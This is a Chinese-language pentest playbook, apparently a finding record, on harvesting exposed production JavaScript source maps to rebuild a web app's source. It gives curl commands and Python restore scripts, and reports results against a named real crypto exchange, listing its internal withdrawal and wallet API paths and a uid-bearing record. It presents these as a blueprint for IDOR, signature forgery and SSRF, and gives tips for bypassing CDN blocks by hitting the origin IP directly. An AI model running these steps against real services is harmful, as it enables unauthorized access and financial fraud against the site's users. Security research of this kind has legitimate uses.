# 生产前端 .js.map 未剥离 → 完整前端源码 + 提现/钱包接口清单

## 适用面与前置
- 目标为 webpack/Vite 构建的 SPA，生产静态目录形如 `/assets/<buildid>-ip/`，bundle 末尾声明 `//# sourceMappingURL=...`。
- `.map` 匿名可达：无需账号、Cookie、Referer。
- 网络层注意：本目标直连即可；若本机有 HTTP 代理导致 TLS 重置/返回代理页，加 `--noproxy '*'`，别把网络问题当成"文件不存在"。
- 判断"是否配置遗漏"的最好办法是拿同域子站/另一套构建做阴性对照。

## 步骤

### 0) 从首页 HTML 现取 bundle 名（hash 随发版变化）
```bash
curl -sk --noproxy '*' https://TARGET/ -o index.html
grep -oE '(src|href)="[^"]+\.js"' index.html | head -50
```

### 1) 看 bundle 末尾是否声明 map
```bash
curl -sk --noproxy '*' -o index.js https://TARGET/assets/<buildid>-ip/index.<hash>.js
tail -c 200 index.js
# 期望：//# sourceMappingURL=index.<hash>.js.map
```

### 2) 匿名取 map（先 -I 看头，再落盘）
```bash
curl -skI --noproxy '*' https://TARGET/assets/<buildid>-ip/index.<hash>.js.map
# 判据：HTTP/1.1 200 / Content-Type: application/octet-stream / Content-Length 十万～百万级
curl -sk --noproxy '*' -o index.js.map https://TARGET/assets/<buildid>-ip/index.<hash>.js.map
head -c 80 index.js.map    # 必须 '{' 开头；若是 '<!DOCTYPE html' 就是 SPA 兜底，属假阳性
```

### 3) 解析 sources / sourcesContent，还原源文件
```python
import json, os
m = json.load(open('index.js.map'))
src = m.get('sources', [])
con = m.get('sourcesContent') or []
print('sources=%d sourcesContent=%d' % (len(src), len(con)))
os.makedirs('restored', exist_ok=True)
for i, (p, c) in enumerate(zip(src, con)):
    if not c:
        continue
    rel = p.replace('webpack://', '').replace('vite://', '').lstrip('./')
    rel = rel.replace('..', '_').replace('/', '_')
    open('restored/%03d_%s' % (i, rel), 'w', encoding='utf-8').write(c)
```

### 4) 按模块精读：先列 sources 路径，再只还原关心的文件
```python
import json
m = json.load(open('index.js.map'))
for i, p in enumerate(m.get('sources', [])):
    if any(k in p for k in ('app/apis', 'withdraw', 'wallet', 'api/')):
        print(i, p)
# 再把对应 sourcesContent[i] 单独写盘
```

### 5) 在还原源码里 grep 接口与字段
```bash
grep -rnE "app/apis|withdraw|/walletClient/|/api/v[0-9]/|uid|bank|address|X-BT-" restored/ | head -200
```

## 判据（缺一不可）
1. 线上 bundle 末尾存在 `//# sourceMappingURL=`。
2. `.map` 匿名返回 200 且为合法 JSON（首字节 `{`），不是 SPA 兜底的 index.html。
3. `sources` 与 `sourcesContent` 条数一致且非空，能还原出真实 `.ts`/`.tsx`/`.vue` 文件。
4. 还原源码中出现线上不可见的信息：内部接口路径、请求参数结构、字段名（如 uid）、硬编码 key/域名等，泄露才成立。

## 本次实测（www.bittap.com，2026-11-10，task#259 / finding#397）
- 主包 map：`GET /assets/261106-143045635-ip/index.a9514ca1.js.map`
  → 200，`Content-Type: application/octet-stream`，1,287,520 bytes，`{"version":3,"file":"index.a9514ca1.js","sources":[...],"sourcesContent":[...]}`，解析成功。
- 页面分包 map：`GET /assets/261106-143045635-ip/index.74ebd7dc.js.map`
  → 200，200,154 bytes；`sources` 含 `../../../app/apis/withdraw.ts`、`../../../app/apis/types/withdraw.ts`，`sourcesContent` 为完整 TS 明文。
  从中可直读：
  - `POST /walletClient/api/v2/order/withdraw`（提现下单）
  - `GET  /walletClient/api/v1/withdraw/order/page`（提现记录分页）
  - `WithdrawRecord` 结构，含 `uid` 字段
- 阴性对照：另一个业务子站（affiliate 后台）同名 chunk 的 `.map` 返回 200 `text/html` 1774 bytes（SPA 兜底首页），说明主站是这套构建的配置遗漏，而非全站统一行为——报告时要写清影响面边界。

## 为什么值钱
- 把后续接口枚举从"猜路径"变成"读源码"：直接拿到内部接口路径 + 参数名 + 返回字段，省掉大量盲打。
- 提现记录结构里出现 `uid`，是 IDOR/越权验证的参数蓝图；但**字段存在 ≠ 越权成立**，服务端是否按 JWT 绑死 uid 必须另做两账号对照实测，不能只凭源码下结论。
- 同一份源码里还能顺带挖硬编码密钥/内部域名/未上线入口，是后续签名伪造、SSRF、内网探测的高性价比入口。

## 失败常见原因
- **404/403**：CDN/nginx 按扩展名拦 `.map`。试带 `?`、大小写变体，或找源站 IP 用 Host 头直打。
- **200 但 text/html**：SPA 兜底路由把不存在路径返回首页，假阳性；必须校验首字节是 `{` 且 Content-Type 不是 html。
- **sourcesContent 为空**：构建只保留 sources 路径，价值降级为目录结构/文件命名，仍可用来猜接口模块。
- **还原 0 个文件 / 解析报错**：多段 map，需递归解析 `sections[].map.sources/sourcesContent`。
- **文件名写死导致 404**：buildid 与 hash 每次发版都变，必须从当前 HTML 现取。